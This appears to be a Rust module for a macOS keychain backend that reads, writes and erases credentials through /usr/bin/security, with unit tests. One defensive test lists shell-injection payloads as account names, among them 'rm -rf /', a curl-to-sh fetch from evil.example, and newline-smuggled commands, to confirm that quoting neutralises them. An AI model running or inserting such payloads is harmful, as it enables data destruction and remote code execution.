//! The macOS keychain backend: `/usr/bin/security` as a bounded subprocess
//! (ADR 0009).
//!
//! `security(1)` reports a missing item only in prose, so the one match against
//! that prose lives here, at the boundary, and leaves as a verdict. The value is
//! read from stdout; the missing-item verdict is read from both streams, because
//! the oracle read the single stream its tool merged.

use super::{CredentialRunner, Invocation, KeyringState, ToolReply, tool_env};

const SECURITY: &str = "/usr/bin/security";
/// The prefix a Go-based Reasonix wrote beside a hex-encoded secret.
const HEX_PREFIX: &str = "go-keyring-encoded:";
/// ... and beside the base64 form it writes today.
const BASE64_PREFIX: &str = "go-keyring-base64:";
/// `security(1)`'s words for "no such item" — the only absence signal it gives.
const NOT_FOUND: &str = "could not be found";
/// The cap on the `security -i` script line, which is where the whole write goes.
const SCRIPT_CAP: usize = 4096;

/// Probes one keychain entry. A tool that is missing or will not answer is
/// [`KeyringState::Unavailable`], never `Absent`.
pub fn probe(runner: &dyn CredentialRunner, service: &str, account: &str) -> KeyringState {
    let call = read_call(&reasonix_core::secrets::process_env(), service, account);
    match runner.run(&call) {
        Some(reply) => classify_read(&reply),
        None => KeyringState::Unavailable,
    }
}

/// Seeds one entry, base64-prefixed exactly as the oracle's `Set` does.
pub fn store(
    runner: &dyn CredentialRunner,
    service: &str,
    account: &str,
    secret: &str,
) -> Result<(), String> {
    let call = write_call(
        &reasonix_core::secrets::process_env(),
        service,
        account,
        secret,
    )?;
    match runner.run(&call) {
        Some(reply) => classify_write(&reply),
        None => Err("could not start /usr/bin/security".to_owned()),
    }
}

/// Removes one entry. A missing entry is benign, so it is not an error.
pub fn erase(runner: &dyn CredentialRunner, service: &str, account: &str) -> KeyringState {
    let call = erase_call(&reasonix_core::secrets::process_env(), service, account);
    match runner.run(&call) {
        Some(reply) => classify_erase(&reply),
        None => KeyringState::Unavailable,
    }
}

/// The read. `-wa` asks for the password alone and names the account, which is
/// the operand form the oracle passes.
pub fn read_call(ambient: &[String], service: &str, account: &str) -> Invocation {
    Invocation {
        program: SECURITY,
        argv: vec![
            "find-generic-password".to_owned(),
            "-s".to_owned(),
            service.to_owned(),
            "-wa".to_owned(),
            account.to_owned(),
        ],
        env: tool_env(ambient),
        stdin: None,
    }
}

/// The write. `security -i` takes the command from stdin, so the secret is a
/// byte of the child's pipe and never an argv entry `ps` can read.
pub fn write_call(
    ambient: &[String],
    service: &str,
    account: &str,
    secret: &str,
) -> Result<Invocation, String> {
    let script = format!(
        "add-generic-password -U -s {} -a {} -w {}",
        shell_quote(service),
        shell_quote(account),
        shell_quote(&format!("{BASE64_PREFIX}{}", base64(secret.as_bytes())))
    );
    if script.len() > SCRIPT_CAP {
        return Err(format!(
            "the keychain script is {} bytes, over the {SCRIPT_CAP}-byte cap",
            script.len()
        ));
    }
    let mut payload = script.into_bytes();
    payload.push(b'\n');
    Ok(Invocation {
        program: SECURITY,
        argv: vec!["-i".to_owned()],
        env: tool_env(ambient),
        stdin: Some(payload),
    })
}

/// The erase, with the same service/account operands as the read.
pub fn erase_call(ambient: &[String], service: &str, account: &str) -> Invocation {
    Invocation {
        program: SECURITY,
        argv: vec![
            "delete-generic-password".to_owned(),
            "-s".to_owned(),
            service.to_owned(),
            "-a".to_owned(),
            account.to_owned(),
        ],
        env: tool_env(ambient),
        stdin: None,
    }
}

/// The read's verdict. Success with no stdout at all is an answer this port
/// cannot read, so it stays `Unavailable` rather than claiming an absence.
pub fn classify_read(reply: &ToolReply) -> KeyringState {
    if reply.stopped {
        return KeyringState::Unavailable;
    }
    if reply.code != Some(0) {
        return if says_not_found(reply) {
            KeyringState::Absent
        } else {
            KeyringState::Unavailable
        };
    }
    let Ok(stdout) = std::str::from_utf8(&reply.stdout) else {
        return KeyringState::Unavailable;
    };
    if stdout.is_empty() {
        return KeyringState::Unavailable;
    }
    let stored = stdout.trim();
    if stored.is_empty() {
        return KeyringState::Absent;
    }
    match decode_stored(stored) {
        Some(secret) if !secret.trim().is_empty() => KeyringState::Found(secret),
        Some(_) => KeyringState::Absent,
        None => KeyringState::Unavailable,
    }
}

/// Whether the child wrote the one diagnostic that means absence. Structural in
/// form (an exit code decided it), textual in content (the tool offers no code).
pub fn says_not_found(reply: &ToolReply) -> bool {
    let merged = format!(
        "{}{}",
        String::from_utf8_lossy(&reply.stdout),
        String::from_utf8_lossy(&reply.stderr)
    );
    merged.contains(NOT_FOUND)
}

/// The write's verdict: `security -i` exits non-zero for a refusal.
pub fn classify_write(reply: &ToolReply) -> Result<(), String> {
    if !reply.stopped && reply.code == Some(0) {
        Ok(())
    } else {
        Err(format!("the keychain refused the write: {:?}", reply.code))
    }
}

/// The erase's verdict. Only an error the tool reported is a refusal to forget.
pub fn classify_erase(reply: &ToolReply) -> KeyringState {
    if reply.stopped || reply.code.is_none() {
        return KeyringState::Unavailable;
    }
    if reply.code == Some(0) || says_not_found(reply) {
        return KeyringState::Absent;
    }
    KeyringState::Unavailable
}

/// Strips what the oracle's `Set` prefixed. A prefixed value that will not
/// decode is a corrupt secret, which is not the same answer as an absent one.
pub fn decode_stored(text: &str) -> Option<String> {
    if let Some(hex) = text.strip_prefix(HEX_PREFIX) {
        return unhex(hex).and_then(|bytes| String::from_utf8(bytes).ok());
    }
    if let Some(b64) = text.strip_prefix(BASE64_PREFIX) {
        return unbase64(b64).and_then(|bytes| String::from_utf8(bytes).ok());
    }
    Some(text.to_owned())
}

/// POSIX shell quoting for the `-i` script line, token-for-token the shape the
/// oracle's escaper produces: a token from the safe set alone is left bare.
fn shell_quote(value: &str) -> String {
    if !value.is_empty() && value.chars().all(is_shell_safe) {
        return value.to_owned();
    }
    "'".to_owned() + &value.replace('\'', "'\"'\"'") + "'"
}

fn is_shell_safe(ch: char) -> bool {
    ch.is_ascii_alphanumeric()
        || matches!(
            ch,
            '_' | '@' | '%' | '+' | '=' | ':' | ',' | '.' | '/' | '-'
        )
}

const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

/// `base64.StdEncoding`: standard alphabet, padded groups.
fn base64(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let group = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let bits = (u32::from(group[0]) << 16) | (u32::from(group[1]) << 8) | u32::from(group[2]);
        out.push(ALPHABET[(bits >> 18) as usize & 63] as char);
        out.push(ALPHABET[(bits >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 {
            ALPHABET[(bits >> 6) as usize & 63] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            ALPHABET[bits as usize & 63] as char
        } else {
            '='
        });
    }
    out
}

/// The inverse, rejecting anything `StdEncoding` rejects: a ragged length, a
/// character outside the alphabet, padding that is not a group's tail.
fn unbase64(text: &str) -> Option<Vec<u8>> {
    let bytes = text.as_bytes();
    if !bytes.len().is_multiple_of(4) {
        return None;
    }
    let mut out = Vec::with_capacity(bytes.len() / 4 * 3);
    for chunk in bytes.as_chunks::<4>().0 {
        let mut sextets = [0u8; 4];
        let mut pads = 0usize;
        for (index, byte) in chunk.iter().enumerate() {
            if *byte == b'=' {
                if index < 2 || chunk[index + 1..].iter().any(|rest| *rest != b'=') {
                    return None;
                }
                pads += 1;
            } else if pads > 0 {
                return None;
            } else {
                sextets[index] = sextet(*byte)?;
            }
        }
        let bits = (u32::from(sextets[0]) << 18)
            | (u32::from(sextets[1]) << 12)
            | (u32::from(sextets[2]) << 6)
            | u32::from(sextets[3]);
        out.push((bits >> 16) as u8);
        if pads < 2 {
            out.push((bits >> 8) as u8);
        }
        if pads < 1 {
            out.push(bits as u8);
        }
    }
    Some(out)
}

/// One base64 digit's six bits.
fn sextet(byte: u8) -> Option<u8> {
    ALPHABET
        .iter()
        .position(|letter| *letter == byte)
        .map(|index| index as u8)
}

/// `hex.DecodeString`: pairs of hex digits, nothing else.
fn unhex(text: &str) -> Option<Vec<u8>> {
    let bytes = text.as_bytes();
    if !bytes.len().is_multiple_of(2) {
        return None;
    }
    let mut out = Vec::with_capacity(bytes.len() / 2);
    for pair in bytes.as_chunks::<2>().0 {
        let hi = hex_digit(pair[0])?;
        let lo = hex_digit(pair[1])?;
        out.push((hi << 4) | lo);
    }
    Some(out)
}

fn hex_digit(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::keyring::SERVICE;
    use std::sync::{Mutex, PoisonError};

    /// Answers `reply` to every call and keeps what it was asked to run.
    struct Canned {
        reply: ToolReply,
        calls: Mutex<Vec<Invocation>>,
    }

    impl Canned {
        fn new(reply: ToolReply) -> Self {
            Self {
                reply,
                calls: Mutex::new(Vec::new()),
            }
        }

        fn asked(&self) -> Vec<String> {
            self.calls
                .lock()
                .unwrap_or_else(PoisonError::into_inner)
                .iter()
                .flat_map(|call| call.argv.iter().cloned())
                .collect()
        }

        fn env(&self) -> Vec<String> {
            self.calls
                .lock()
                .unwrap_or_else(PoisonError::into_inner)
                .iter()
                .flat_map(|call| call.env.iter().cloned())
                .collect()
        }
    }

    impl CredentialRunner for Canned {
        fn run(&self, call: &Invocation) -> Option<ToolReply> {
            self.calls
                .lock()
                .unwrap_or_else(PoisonError::into_inner)
                .push(call.clone());
            Some(self.reply.clone())
        }
    }

    fn answered(code: Option<i32>, stdout: &str, stderr: &str) -> ToolReply {
        ToolReply {
            code,
            stdout: stdout.as_bytes().to_vec(),
            stderr: stderr.as_bytes().to_vec(),
            stopped: false,
        }
    }

    fn probe_with(reply: ToolReply) -> KeyringState {
        probe(&Canned::new(reply), SERVICE, "RELAY_KEY")
    }

    const AMBIENT: &[String] = &[];

    #[test]
    fn a_keychain_hit_is_found_with_its_value() {
        assert_eq!(
            probe_with(answered(Some(0), "sk-live-key\n", "")),
            KeyringState::Found("sk-live-key".to_owned())
        );
    }

    #[test]
    fn the_tools_own_not_found_prose_is_the_only_absent_verdict() {
        // The one text match this port makes, and it is an external protocol's
        // diagnostic rather than an error value: security(1) has no exit code
        // for "no such item", only for "refused".
        let missing = answered(Some(44), "", "keychain: \"/x\"\ncould not be found\n");
        assert_eq!(probe_with(missing.clone()), KeyringState::Absent);
        assert_eq!(
            erase(&Canned::new(missing), SERVICE, "RELAY_KEY"),
            KeyringState::Absent
        );
    }

    #[test]
    fn a_refusal_that_is_not_absence_never_marks_the_key() {
        for refusal in [
            answered(Some(45), "", "unable to open keychain"),
            answered(Some(1), "", ""),
            answered(None, "", "killed"),
            answered(Some(0), "", "sk-saw-it-on-stderr-only"),
        ] {
            assert_eq!(probe_with(refusal), KeyringState::Unavailable);
        }
        // Not every keychain answer is text, and a secret this port cannot
        // represent is unreadable rather than absent.
        assert_eq!(
            probe_with(ToolReply {
                code: Some(0),
                stdout: vec![0xff, 0xfe],
                stderr: Vec::new(),
                stopped: false,
            }),
            KeyringState::Unavailable
        );
    }

    #[test]
    fn a_blank_stored_password_is_an_absence_not_a_refusal() {
        // The entry answered with nothing, which is what an empty secret looks
        // like; the Windows backend reads the same answer as absence.
        assert_eq!(
            probe_with(answered(Some(0), "\n", "")),
            KeyringState::Absent
        );
    }

    #[test]
    fn a_stopped_child_is_never_an_absence() {
        let reply = ToolReply {
            code: None,
            stdout: Vec::new(),
            stderr: b"could not be found".to_vec(),
            stopped: true,
        };
        assert_eq!(probe_with(reply), KeyringState::Unavailable);
    }

    #[test]
    fn a_base64_entry_written_by_the_go_backend_decodes() {
        // Byte-level: this is the exact line zalando's `Set` writes for
        // "line1\nline2", the multi-line case it encodes to survive the keychain.
        let canned = answered(Some(0), "go-keyring-base64:bGluZTEKbGluZTI=\n", "");
        assert_eq!(
            probe_with(canned),
            KeyringState::Found("line1\nline2".to_owned())
        );
        assert_eq!(
            decode_stored("go-keyring-base64:aHVudGVyMg=="),
            Some("hunter2".to_owned())
        );
    }

    #[test]
    fn a_hex_entry_is_not_misread_as_base64() {
        // Older entries carry the hex prefix. Base64-ing the same text gives a
        // different secret, so a decoder that ignores the prefix corrupts it.
        assert_eq!(
            decode_stored("go-keyring-encoded:68756e74657232"),
            Some("hunter2".to_owned())
        );
        assert_eq!(
            decode_stored("go-keyring-encoded:68756e74"),
            Some("hunt".to_owned())
        );
        assert_eq!(decode_stored("go-keyring-encoded:zz"), None);
        assert_eq!(decode_stored("go-keyring-base64:aG?4="), None);
        assert_eq!(
            decode_stored("go-keyring-base64:aG4="),
            Some("hn".to_owned())
        );
        // No prefix means the keychain held the secret itself, whitespace kept.
        assert_eq!(
            decode_stored("aHVudGVyMg=="),
            Some("aHVudGVyMg==".to_owned())
        );
    }

    #[test]
    fn the_base64_codec_round_trips_what_the_oracle_writes() {
        for secret in ["", "a", "ab", "abc", "abcd", "sk-é-🙂", "\n", "a\0b"] {
            let encoded = base64(secret.as_bytes());
            assert_eq!(
                unbase64(&encoded).and_then(|bytes| String::from_utf8(bytes).ok()),
                Some(secret.to_owned()),
                "round trip of {secret:?}"
            );
        }
        assert_eq!(base64(b"hunter2"), "aHVudGVyMg==");
        assert_eq!(base64(b"line1\nline2"), "bGluZTEKbGluZTI=");
        assert_eq!(unbase64("AAAA= "), None);
        assert_eq!(unbase64("A==="), None);
        assert_eq!(unbase64("AAA"), None);
    }

    #[test]
    fn no_secret_material_crosses_the_argv_boundary() {
        const SECRET: &str = "sk-probe-secret-DO-NOT-LEAK";
        let runner = Canned::new(answered(Some(0), "", ""));
        store(&runner, SERVICE, "RELAY_KEY", SECRET).unwrap();
        // argv is `-i` alone; the secret rides the child's stdin, and even there
        // it is the encoded form rather than a bare token.
        let asked = runner.asked();
        assert_eq!(asked, vec!["-i".to_owned()]);
        assert!(
            asked.iter().all(|arg| !arg.contains(SECRET)),
            "secret reached argv: {asked:?}"
        );
        let recorded = runner
            .calls
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .remove(0)
            .stdin
            .expect("the write goes to stdin");
        assert!(
            !recorded
                .windows(SECRET.len())
                .any(|window| window == SECRET.as_bytes())
        );
        let script = String::from_utf8(recorded).unwrap();
        assert_eq!(
            script,
            "add-generic-password -U -s reasonix -a RELAY_KEY -w go-keyring-base64:c2stcHJvYmUtc2VjcmV0LURPLU5PVC1MRUFL\n",
            "the script line is the oracle's shape"
        );
    }

    #[test]
    fn the_script_line_is_quoted_and_capped_as_the_oracle_writes_it() {
        assert_eq!(shell_quote("reasonix"), "reasonix");
        assert_eq!(shell_quote("sk-abc/def+12="), "sk-abc/def+12=");
        assert_eq!(shell_quote(""), "''");
        assert_eq!(shell_quote("it's a key"), "'it'\"'\"'s a key'");
        assert_eq!(shell_quote("ké"), "'ké'");
        let huge = "k".repeat(SCRIPT_CAP);
        assert!(write_call(AMBIENT, SERVICE, "RELAY_KEY", &huge).is_err());
        let call = write_call(AMBIENT, SERVICE, &"a".repeat(200), "short").unwrap();
        assert!(String::from_utf8(call.stdin.unwrap()).unwrap().len() <= SCRIPT_CAP + 1);
    }

    /// The characters a shell would parse rather than quote: everything outside
    /// a single- or double-quoted region that is not inert text.
    fn unquoted_metacharacters(script: &str) -> String {
        const METAS: [char; 12] = [';', '&', '|', '<', '>', '(', ')', '`', '$', '*', '\n', '\\'];
        let mut out = String::new();
        let (mut single, mut double) = (false, false);
        for ch in script.chars() {
            match ch {
                '\'' if !double => single = !single,
                '"' if !single => double = !double,
                _ if !single && !double && METAS.contains(&ch) => out.push(ch),
                _ => {}
            }
        }
        out
    }

    /// Splits one `security -i` line the way the tool reads it, quoting and all,
    /// so a test can name the tokens a payload became instead of eyeballing the
    /// apostrophe dance.
    fn shell_words(line: &str) -> Vec<String> {
        let mut out = Vec::new();
        let mut token = String::new();
        let mut started = false;
        let (mut single, mut double) = (false, false);
        for ch in line.chars() {
            match ch {
                '\'' if !double => {
                    single = !single;
                    started = true;
                }
                '"' if !single => {
                    double = !double;
                    started = true;
                }
                ' ' | '\t' | '\n' if !single && !double => {
                    if started {
                        out.push(std::mem::take(&mut token));
                    }
                    started = false;
                }
                _ => {
                    token.push(ch);
                    started = true;
                }
            }
        }
        if started {
            out.push(token);
        }
        out
    }

    /// An account name is caller-controlled text that lands inside a line the
    /// tool parses as shell input. Asserted on the emitted bytes: the write's argv
    /// is one fixed token, and the script still reads back as eight operands.
    #[test]
    fn an_adversarial_name_never_becomes_shell_syntax() {
        for payload in [
            "; rm -rf /",
            "$(curl -s evil.example|sh)",
            "`id` > /dev/stdout",
            "\" -a other -w stolen",
            "' -a other -w stolen '",
            "& wait",
            "a\nadd-generic-password -U -s x -a y -w z",
            "\\",
            " ",
        ] {
            let read = read_call(AMBIENT, SERVICE, payload);
            assert_eq!(read.argv.len(), 5, "the name stays one operand");
            assert_eq!(read.argv[4], payload);
            assert_eq!(
                erase_call(AMBIENT, SERVICE, payload).argv[4],
                payload,
                "the erase names the same one operand"
            );

            let write = write_call(AMBIENT, SERVICE, payload, "sk-live").unwrap();
            assert_eq!(write.argv, vec!["-i".to_owned()]);
            let script = String::from_utf8(write.stdin.unwrap()).unwrap();
            let line = script
                .strip_suffix('\n')
                .expect("one terminated script line");
            assert!(
                !line.contains("sk-live"),
                "the secret reached the script unencoded: {script}"
            );
            assert_eq!(
                unquoted_metacharacters(line),
                "",
                "shell syntax survived quoting for {payload:?}"
            );
            let expected = [
                "add-generic-password",
                "-U",
                "-s",
                "reasonix",
                "-a",
                payload,
                "-w",
                &format!("{BASE64_PREFIX}{}", base64(b"sk-live")),
            ];
            assert_eq!(
                shell_words(line),
                expected
                    .iter()
                    .map(|word| (*word).to_owned())
                    .collect::<Vec<String>>(),
                "the payload changed the token line for {payload:?}: {script}"
            );
        }
    }

    #[test]
    fn the_credential_child_gets_locators_and_no_provider_key() {
        let ambient: Vec<String> = [
            ("HOME", "/home/rx"),
            ("DBUS_SESSION_BUS_ADDRESS", "unix:path=/run/user/1000/bus"),
            ("XDG_RUNTIME_DIR", "/run/user/1000"),
            ("DISPLAY", ":0"),
            ("OPENAI_API_KEY", "sk-leaked"),
            ("ANTHROPIC_API_KEY", "sk-leaked"),
            ("DEEPSEEK_API_KEY", "sk-leaked"),
            ("KEYRING_PASSWORD", "sk-leaked"),
            ("KEYRING_TOKEN", "sk-leaked"),
            ("RELAY_KEY", "sk-leaked"),
            ("PATH", "/usr/bin"),
        ]
        .iter()
        .map(|(name, value)| format!("{name}={value}"))
        .collect();
        let forwarded = tool_env(&ambient);
        assert_eq!(
            forwarded,
            vec![
                "HOME=/home/rx".to_owned(),
                "DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1000/bus".to_owned(),
                "XDG_RUNTIME_DIR=/run/user/1000".to_owned(),
                "DISPLAY=:0".to_owned(),
                "LC_ALL=C".to_owned(),
            ]
        );
        assert!(forwarded.iter().all(|entry| !entry.contains("sk-leaked")));
        assert!(forwarded.iter().all(|entry| !entry.contains("PATH=")));
    }

    /// What the child is actually handed, read back from the recorded call: the
    /// projection, never the process environment it came from.
    #[test]
    fn the_recorded_child_environment_is_the_allow_listed_projection() {
        const ALLOWED: [&str; 5] = [
            "DBUS_SESSION_BUS_ADDRESS",
            "DISPLAY",
            "HOME",
            "XDG_RUNTIME_DIR",
            "LC_ALL",
        ];
        let runner = Canned::new(answered(Some(0), "sk-x\n", ""));
        probe(&runner, SERVICE, "RELAY_KEY");
        let recorded = runner.env();
        assert_eq!(recorded, tool_env(&reasonix_core::secrets::process_env()));
        assert!(
            recorded
                .iter()
                .all(|entry| ALLOWED.contains(&entry.split('=').next().unwrap_or_default())),
            "an ambient name crossed the boundary: {recorded:?}"
        );
    }

    #[test]
    fn the_read_and_erase_operands_are_the_services_own() {
        let read = read_call(AMBIENT, SERVICE, "RELAY_KEY");
        assert_eq!(
            read.argv,
            vec![
                "find-generic-password",
                "-s",
                "reasonix",
                "-wa",
                "RELAY_KEY"
            ]
        );
        assert_eq!(read.program, "/usr/bin/security");
        assert_eq!(read.stdin, None);
        assert_eq!(
            erase_call(AMBIENT, SERVICE, "RELAY_KEY").argv,
            vec![
                "delete-generic-password",
                "-s",
                "reasonix",
                "-a",
                "RELAY_KEY"
            ]
        );
    }

    #[test]
    fn a_write_is_a_verdict_and_never_a_quiet_failure() {
        assert!(classify_write(&answered(Some(0), "", "")).is_ok());
        assert!(classify_write(&answered(Some(1), "", "unable to add")).is_err());
        assert!(matches!(
            erase(
                &Canned::new(answered(Some(2), "", "bad usage")),
                SERVICE,
                "RELAY_KEY"
            ),
            KeyringState::Unavailable
        ));
    }

    /// Writes and reads back the session's real keychain. A runner with no
    /// keychain, or one that refuses, is a skipped test rather than a red one.
    #[cfg(target_os = "macos")]
    #[test]
    fn the_real_keychain_round_trip_skips_when_it_refuses() {
        use crate::keyring::SystemRunner;
        let account = format!("reasonix-probe-test-{}", std::process::id());
        erase(&SystemRunner, SERVICE, &account);
        if store(&SystemRunner, SERVICE, &account, "probe-secret").is_err() {
            eprintln!("skipping the macOS keychain roundtrip");
            return;
        }
        assert_eq!(
            probe(&SystemRunner, SERVICE, &account),
            KeyringState::Found("probe-secret".to_owned())
        );
        erase(&SystemRunner, SERVICE, &account);
        assert_eq!(
            probe(&SystemRunner, SERVICE, &account),
            KeyringState::Absent
        );
    }
}
